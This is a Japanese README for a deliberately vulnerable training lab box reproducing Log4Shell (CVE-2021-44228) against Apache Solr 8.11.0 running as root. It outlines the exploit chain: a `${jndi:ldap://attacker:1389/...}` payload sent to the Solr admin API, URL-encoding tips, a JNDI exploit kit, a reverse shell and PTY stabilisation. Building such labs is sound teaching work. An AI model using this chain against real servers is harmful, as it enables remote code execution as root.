# box2-log4shell — Log4Shell (CVE-2021-44228)

vulhub の `log4j/CVE-2021-44228`（Apache Solr 8.11.0 / Log4j 2.14.1）を **vendoring** して使う。
Solr はただの題材で、本体の脆弱性は Log4j 側。入力が `${jndi:...}` を解釈してしまい、一撃で RCE になる。

- 出典: https://github.com/vulhub/vulhub/tree/master/log4j/CVE-2021-44228
- ライセンス: MIT License — Copyright (c) 2017-present phith0n, https://vulhub.org
- 上流構成の証跡: `docker-compose.yml`（この箱の原文コピー。**直接は使わない**）
- 実際の配線: リポジトリ直下 `compose.yaml` の `box2-log4shell` サービス（`./boxes/box2-log4shell` を build）
- ハンズオン用の薄い追加: `Dockerfile`（`vulhub/solr:8.11.0` を土台に **python3 と root.txt だけ**を被せる。
  脆弱性構成・root 実行・起動挙動はベースのまま不変）

## 攻撃チェーン
1. Solr 管理 API `/solr/admin/cores?action=...` にペイロードを入れると、`action` の値が Log4j でログ出力される。
2. `${jndi:ldap://attacker:1389/...}` が解釈され、対象 JVM が攻撃箱の LDAP(1389)へ問い合わせ。
3. 攻撃箱の JNDI サーバ(JNDI-Exploit-Kit)が悪性 Reference を返す → 対象が攻撃箱 HTTP(8180)から
   クラスを取得・実行（**対象 JDK 1.8.0_102 < 8u191 でリモート codebase 読込が許可**）→ リバースシェル。
4. **このイメージの Solr は root 実行**なので、一撃 RCE で**そのまま root**（権限昇格は不要）。
   box1 が「段階的に root へ」なのに対し、box2 は「有名 CVE 一撃で即 root」という対比。

> 送信時の注意: ペイロードは **URL エンコード必須**（`{` `}` は素のクエリだと Jetty に落とされ発火しない。
> `curl -G --data-urlencode` を使う）。詳細は手順書。

手順の具体は `docs/handson/02-box2-log4shell.md`、攻撃箱側の道具立ては
`attacker/exploits/box2/`（`fetch-jndi-kit.sh` / `README.md`）。

## 構成・公開ポート
- イメージ: `vulhub/solr:8.11.0` を土台にした薄いラッパを build（土台は初回 build 時に Docker Hub から取得）。
  追加は **python3**（box1 で学んだ `python3 -c 'import pty; pty.spawn("/bin/bash")'` の PTY 安定化を box2 でも試す。
  土台は Debian 8/jessie で既定 apt が消えているため archive.debian.org から導入）と、**/root/root.txt フラグ**のみ。
- 公開: **8983 のみ**（ホスト `http://localhost:8983` で Solr 管理 UI）。
  上流が公開する **5005(JVM リモートデバッグ/JDWP) は公開しない**（ハンズオン不要＝最小ポート方針）。
- ネットワーク: `labnet`。攻撃箱からは `box2-log4shell.local:8983`（短い `box2-log4shell` も可）。
- アーキ: `vulhub/solr` は **amd64 のみ**配布 → Apple Silicon 等 arm64 では**エミュレーション実行**
  （compose で `platform: linux/amd64` を明示。起動はやや遅いことがあるが動作する）。

## 意図的な脆弱性（教材ポイント）
- 信頼できない入力を**ロギングライブラリに素通し** → `${jndi:...}` 解釈で外部クラス読込・実行。
- 題材アプリ(Solr)自体ではなく**依存ライブラリ(Log4j)**が穴という構図。

## 通し確認（2026-11-13 実機・Apple Silicon）
- [x] `make up` → `docs/handson/02` の 0〜4 を通しで RCE 成立を確認（攻撃箱 Kali の JRE で
      JNDI-Exploit-Kit が起動、`ExecTemplateJDK8` 取得 → `nc` に **root シェル**）。
- 確認できた要点: ①ペイロードは **URL エンコード必須**（素だと `{}` が落ちて未発火）、
  ②リンクは **JDK 1.8 / trustURLCodebase true** のものを使う、③kit の ref は起動毎に変わる、
  ④安定化は box1 と同じ `python3`（import pty）が使える（`script` 版も代替として可）。
  JRE フォールバック(公式 Docker)は未使用（Kali の JRE で動作）。
- ⚠️ python3 と root.txt を追加したのはこの通し確認の **後**（上流 jessie の apt を archive 経由で導入）。
  再度 `make up`（build）して 5〜6（安定化 → `cat /root/root.txt`）まで要通し確認。
